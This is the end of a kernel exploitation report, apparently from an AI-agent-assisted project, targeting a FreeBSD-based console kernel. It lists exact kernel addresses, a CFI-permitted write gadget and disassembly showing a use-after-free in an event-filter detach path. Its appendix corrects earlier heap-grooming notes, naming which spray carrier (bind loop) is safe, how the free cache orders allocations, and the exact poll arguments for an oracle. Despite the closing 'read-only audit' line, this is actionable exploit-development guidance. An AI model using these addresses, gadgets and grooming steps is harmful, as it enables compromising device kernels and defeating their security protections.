| `0xffffffff80644270` | `0x444270` | `uma_zalloc` |
| `0xffffffff80644ab0` | `0x444ab0` | `uma_zfree` |
| `0xffffffff80645840` | `0x445840` | per-CPU bucket insert / dump |
| `0xffffffff80644d70` | `0x444d70` | free-bucket capacity/low-water init |
| `0xffffffff80460c20` | `0x260c20` | `bzero` (M_ZERO helper) |
| `0xffffffff8051f790` | `0x31f790` | EVFILT -15 attach |
| `0xffffffff8051f8c0` | `0x31f8c0` | EVFILT -15 detach (free, no drain) |
| `0xffffffff8051d5c0` | `0x31d5c0` | `kqueue_close` |
| `0xffffffff806f3860` | `0x4f3860` | `SceFastTaskq` worker |
| `0xffffffff80472868` | `0x272868` | `jmp 0x80e30f60` thunk (CFI in-set) |
| `0xffffffff80e30f60` | `0xc30f60` | `mov [rdi],esi; ret` |
| `0xffffffff805ba970` | `0x3ba970` | `aio_submit_cmd` handler |
| `0xffffffff805baae4` | `0x3baae4` | descriptor `malloc(count*0x28)` |
| `0xffffffff805bacad` | `0x3bacad` | batch reqhdr `malloc(n*0x58)` |
| `0xffffffff805bae31` | `0x3bae31` | qe `malloc(0x58)` |
| `0xffffffff805b81f0` | `0x3b81f0` | `aio_multi_delete` |
| `0xffffffff805bcef0` | `0x3bcef0` | proc-exit AIO teardown |
| `0xffffffff80738e10` | `0x538e10` | `bind` handler / getsockaddr |
| `0xffffffff806f715c` | `0x4f715c` | poll maxfilesperproc check |
| `0xffffffff81cd94b0` | `0x1ad94b0` | malloc_type `kqueue` |
| `0xffffffff81d0f030` | `0x1b0f030` | malloc_type `soname` |
| `0xffffffff81d01c58` | `0x1b01c58` | slab descriptor: 125 items / 0x80 bytes |
| `0xffffffff82e3c390` | `0x2c3c390` | malloc class table (0x30/entry) |
| `0xffffffff8400b460` | BSS | size -> class byte table |
| `0xffffffff83b60428` | BSS | `maxfilesperproc` |
| `0xffffffff83783970` | BSS | `SceFastTaskq` |

## Appendix B — load-bearing instruction evidence

```
; attach: hook malloc(0x68, kqueue, M_WAITOK), no M_ZERO
8051f81f  mov edi,0x68
8051f824  mov edx,2
8051f829  call 0xffffffff80e314c0
8051f86d  mov dword [rax+0x50],0
8051f874  mov [rax+0x58],0x80472120
8051f878  mov [rax+0x60],rbx

; detach: cancel only, then free
8051f8e8  call 0xffffffff80cece10
8051f940  jmp  0xffffffff80e31770

; AIO descriptor: count*0x28, M_ZERO, then copyin
805baac9  lea eax,[r14*8]
805baadd  lea r13d,[rax+rax*4]
805baae4  call 0xffffffff80e314c0
805bab0c  call 0xffffffff80460eb0

; M_ZERO zeroes the zone item size (128), not the requested 0x58
806448ca  test dword [rbp-0x4c],0x100
806448dc  mov esi,dword [rbx+0xcc]
806448e5  call 0xffffffff80460c20

; free resolves the zone from the slab, caller type only for stats
80e317d1  mov rdi,[rax+0x50]
80e317dc  call 0xffffffff80644ab0

; per-CPU cache
806442a8  mov eax,dword gs:[0x34]
806442ce  lea r14,[rbx+rax+0x180]

; bind malloc/copyin/free (no ZERO)
80738e53  call 0xffffffff80e314c0
80738e7b  call 0xffffffff80460eb0
80738e84  mov byte [r14],bl
80738ea7  call 0xffffffff80e31770

; poll oracle
806f7148  cmp r12d,0x401
806f716b  cmp r12d,[maxfilesperproc]
806f7172  ja  EINVAL
```

## Appendix C — corrections to earlier notes

1. **AGENT.md §14.4 / pivot_findings “write 128 then `poll(129)`”.** Invalid.
   `poll` only checks `maxfilesperproc` at `nfds >= 0x401`; `poll(129)` never
   reaches the compare. Use `poll(0x401)` and write a value < 0x401 (0x100 is
   safe).
2. **probe433 note “the array is freed immediately” with `fd=-1`.** The
   descriptor array is owned by the AIO object and freed only by
   `aio_multi_delete`/proc exit. Only qes complete/free. The array persists.
3. **“Bulk-free-then-spray puts zeroed ta_func on hooks (panic)”.** Correct,
   but the reason is the qe `M_ZERO` over the whole 128-byte slot; the
   descriptor array itself is fully overwritten by `copyin`. This makes bulk
   AIO unsafe, while bind (no ZERO) is safe.
4. **“A single free is LIFO”.** False. The free goes to `cache[0]`; `malloc`
   pops `cache[1]`. A dump is triggered only by a later free finding `cache[0]`
   full; the triggering free is not in the dump.
5. **“125-free flush makes the hook visible”.** Only if the hook was freed
   before the dump-triggering free and is selected by the PRNG transfer; from
   an empty bucket 125 frees do not even dump. Use the bind loop, not a fixed
   125-free flush.
6. **“AIO count=3 is the order-independent persistent spray”.** It is
   persistent, but the 3 qes make it unsafe after a flush. Persistent *content*
   via bind is the better carrier.

---

*End of report. Read-only audit; no exploit or console changes.*
